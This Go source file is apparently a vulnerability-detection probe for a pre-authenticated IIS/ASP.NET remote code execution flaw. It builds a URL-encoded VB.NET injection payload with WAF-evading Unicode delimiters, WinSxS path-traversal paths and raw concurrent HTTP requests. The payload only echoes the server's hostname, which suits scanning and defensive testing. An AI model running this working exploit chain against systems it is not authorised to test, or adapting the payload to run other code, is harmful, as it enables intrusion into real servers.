package main

// NemesIIS (CVE-2026-142748) detection.
//
// Pre-authenticated RCE in IIS + ASP.NET Framework via path traversal to
// WinSxS directories containing ASP.NET web administration components.
//
// Detection-only probe: the VB.NET payload writes the server's MachineName
// to the HTTP response body and exits. No files are written or modified on
// the target, no commands are run, and no connections other than the single
// probe GET request are opened.
//
// The probe sends a specially constructed GET path that:
//  1. Begins with an ASP.NET cookieless session token: /(X(A))/
//  2. Embeds URL-encoded VB.NET code that calls r.Write("NEMESIIS-RCE:<hostname>")
//  3. Uses /.../... path traversal (four times) to reach a WinSxS directory
//  4. Addresses default.aspx inside a known ASP.NET web-admin WinSxS directory
//  5. Appends \..\.. backslash traversal sequences in the query string
//
// If the target compiles and executes the injected payload, the response body
// starts with "NEMESIIS-RCE:" followed by the server's hostname. Any other
// response (400, 404, 500, empty body, timeout) is treated as not vulnerable.
//
// References: CVE-2026-142748 / github.com/ynsmroztas/iisniper (MIT)

import (
	"bufio"
	"context"
	"crypto/tls"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"time"
)

// nemMarker is the prefix the VB.NET payload writes to the response body
// when the target is vulnerable.
const nemMarker = "NEMESIIS-RCE:"

// nemUQ is U+201D RIGHT DOUBLE QUOTATION MARK. ASP.NET accepts it as a
// string delimiter in VB.NET source, and many WAFs do not block it.
const nemUQ = "”"

// nemLS is U+2028 LINE SEPARATOR. ASP.NET treats it as a line terminator
// in VB.NET source, allowing multi-line code inside a URL segment.
const nemLS = " "

// nemWinSxS is the list of known WinSxS directory names for ASP.NET
// web administration components. The probe tries them in order and stops
// at the first confirmed hit.
var nemWinSxS = []string{
	// x86 / .NET 4.x
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
	// amd64 / .NET 4.x
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
	// Windows 10 / Server 2016+
	"amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
	"amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808",
	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e",
	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629",
}

// nemBuildPayload returns the VB.NET detection payload.
// When ASP.NET compiles and executes this code it writes "NEMESIIS-RCE:<hostname>"
// to the HTTP response and terminates the response. The nonce is a short
// suffix that appears after a VB comment quote and makes each URL unique.
func nemBuildPayload(nonce string) string {
	q := nemUQ
	s := nemLS
	return q + `,1)` + s +
		`#If P=0` + s +
		`End Sub` + s +
		`Shared Sub New` + s +
		`Dim r=HttpContext.Current.Response` + s +
		`r.Write(` + q + `NEMESIIS-R` + q + `)` + s +
		`r.Write(` + q + `CE:` + q + `)` + s +
		`r.Write(System.Environment.MachineName)` + s +
		`r.Flush` + s +
		`r.End` + s +
		`End Sub` + s +
		`Sub R(__ctrl)` + s +
		`#Const P=1` + s +
		`#EndIf` + s +
		`'` + nonce
}

// nemBuildPath builds the probe URL path for one WinSxS directory entry.
// The structure matches the dinosn / build_path_dinosn style from iisniper.
func nemBuildPath(winsxsDir, nonce string) string {
	payload := nemBuildPayload(nonce)
	encoded := nemPercentEncode(payload)
	pad := strings.Repeat("s", 42)
	backtrack := strings.Repeat(`\..`, 14)
	return "/(X(A))/" + encoded +
		"/.../.../.../.../.../.../.../..." +
		"/Windows/WinSxS/" + winsxsDir + "/default.aspx" +
		"/" + pad + "/.." +
		"?" + backtrack + "?x"
}

// nemPercentEncode encodes s for use in a URL path, matching Python's
// urllib.parse.quote(s, safe=":,)=('"). Unreserved characters (letters,
// digits, _.-~) and the explicit safe set are kept as-is; every other
// byte (including multi-byte UTF-8 sequences) is percent-encoded.
func nemPercentEncode(s string) string {
	var b strings.Builder
	const safe = ":,)=('"
	for _, r := range s {
		if r >= 'A' && r <= 'Z' || r >= 'a' && r <= 'z' || r >= '0' && r <= '9' ||
			r == '_' || r == '.' || r == '-' || r == '~' || strings.ContainsRune(safe, r) {
			b.WriteRune(r)
		} else {
			for _, byt := range []byte(string(r)) {
				fmt.Fprintf(&b, "%%%02X", byt)
			}
		}
	}
	return b.String()
}

// nemRawGet sends a raw HTTP/1.1 GET request using a direct TCP connection,
// bypassing Go's URL normalization (which would strip the backslash traversal
// sequences from the path). It returns the HTTP status code and the first
// 64 KiB of the response body. TLS certificate verification is intentionally
// skipped because bug-bounty targets often have self-signed or misconfigured
// certificates.
func nemRawGet(ctx context.Context, baseURL, rawPath string, timeout time.Duration) (status int, body string, err error) {
	u, parseErr := url.Parse(baseURL)
	if parseErr != nil {
		return 0, "", parseErr
	}
	host := u.Hostname()
	port := u.Port()
	if port == "" {
		if u.Scheme == "https" {
			port = "443"
		} else {
			port = "80"
		}
	}

	deadline := time.Now().Add(timeout)
	dialer := &net.Dialer{Deadline: deadline}
	conn, dialErr := dialer.DialContext(ctx, "tcp", net.JoinHostPort(host, port))
	if dialErr != nil {
		return 0, "", dialErr
	}
	defer conn.Close()
	conn.SetDeadline(deadline) //nolint:errcheck

	var rwc io.ReadWriteCloser = conn
	if u.Scheme == "https" {
		//nolint:gosec // InsecureSkipVerify intentional: bug-bounty targets may have self-signed certs
		tlsConn := tls.Client(conn, &tls.Config{
			ServerName:         host,
			InsecureSkipVerify: true,
		})
		if hsErr := tlsConn.Handshake(); hsErr != nil {
			return 0, "", hsErr
		}
		rwc = tlsConn
	}

	// Use u.Host for the Host header (preserves non-default port).
	hostHdr := u.Host
	if u.Port() == "" {
		hostHdr = host
	}
	reqLine := fmt.Sprintf("GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: close\r\n\r\n",
		rawPath, hostHdr)
	if _, writeErr := io.WriteString(rwc, reqLine); writeErr != nil {
		return 0, "", writeErr
	}

	// Build a minimal *http.Request so ReadResponse knows this is a GET
	// and may have a body.
	fakeReq, _ := http.NewRequest(http.MethodGet, baseURL, nil)
	resp, readErr := http.ReadResponse(bufio.NewReader(rwc), fakeReq)
	if readErr != nil {
		return 0, "", readErr
	}
	defer resp.Body.Close()
	buf, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
	return resp.StatusCode, string(buf), nil
}

// nemProbeOne checks a single URL for CVE-2026-142748 by trying every
// known WinSxS path in order. It stops on the first confirmed hit or
// when the context is cancelled. The nonce argument is a short string
// that makes each probe request unique.
func nemProbeOne(ctx context.Context, baseURL, nonce string, timeout time.Duration) (vuln bool, hostname, winsxsDir string) {
	for _, dir := range nemWinSxS {
		if ctx.Err() != nil {
			return false, "", ""
		}
		path := nemBuildPath(dir, nonce)
		status, body, err := nemRawGet(ctx, baseURL, path, timeout)
		if err != nil || status == 0 {
			continue
		}
		if strings.Contains(body, nemMarker) {
			hn := body
			if idx := strings.Index(hn, nemMarker); idx >= 0 {
				hn = hn[idx+len(nemMarker):]
				if sp := strings.IndexAny(hn, " \t\r\n"); sp >= 0 {
					hn = hn[:sp]
				}
				if len(hn) > 64 {
					hn = hn[:64]
				}
			}
			return true, hn, dir
		}
	}
	return false, "", ""
}

// nemIsIIS returns true when the probe result's Server header suggests
// the target is running Microsoft IIS or an ASP.NET application.
// Hosts without a Server header are also checked; a WAF may hide it.
func nemIsIIS(r probeResult) bool {
	srv := strings.ToLower(r.Server)
	if srv == "" {
		return true // unknown: probe anyway, it costs one round-trip
	}
	return strings.Contains(srv, "iis") ||
		strings.Contains(srv, "microsoft") ||
		strings.Contains(srv, "asp")
}

// nemCheckResult holds the outcome for one probed host.
type nemCheckResult struct {
	URL    string
	Host   string // hostname from NEMESIIS-RCE:<hostname> in the body
	Vuln   bool
	WinSxS string
}

// checkNemesIIS probes the given live hosts for CVE-2026-142748.
// It respects the pipeline context (cancellable), limits concurrency to
// the given value, and returns one result per IIS host probed.
func checkNemesIIS(ctx context.Context, probes []probeResult, concurrency int, timeout time.Duration) []nemCheckResult {
	if concurrency < 1 {
		concurrency = 5
	}
	if concurrency > 20 {
		concurrency = 20 // cap: each probe sends up to ~27 HTTP requests
	}
	if timeout <= 0 {
		timeout = 15 * time.Second
	}

	sem := make(chan struct{}, concurrency)
	var mu sync.Mutex
	var results []nemCheckResult
	var wg sync.WaitGroup

	// Use the current Unix nanosecond as a nonce suffix for this batch.
	nonce := fmt.Sprintf("%x", time.Now().UnixNano())

	for _, pr := range probes {
		if ctx.Err() != nil {
			break
		}
		if !nemIsIIS(pr) {
			continue
		}
		pr := pr // capture for goroutine
		wg.Add(1)
		sem <- struct{}{}
		go func() {
			defer wg.Done()
			defer func() { <-sem }()
			if ctx.Err() != nil {
				return
			}
			vuln, hostname, dir := nemProbeOne(ctx, pr.URL, nonce, timeout)
			res := nemCheckResult{URL: pr.URL, Host: hostname, Vuln: vuln, WinSxS: dir}
			mu.Lock()
			results = append(results, res)
			mu.Unlock()
		}()
	}
	wg.Wait()
	return results
}
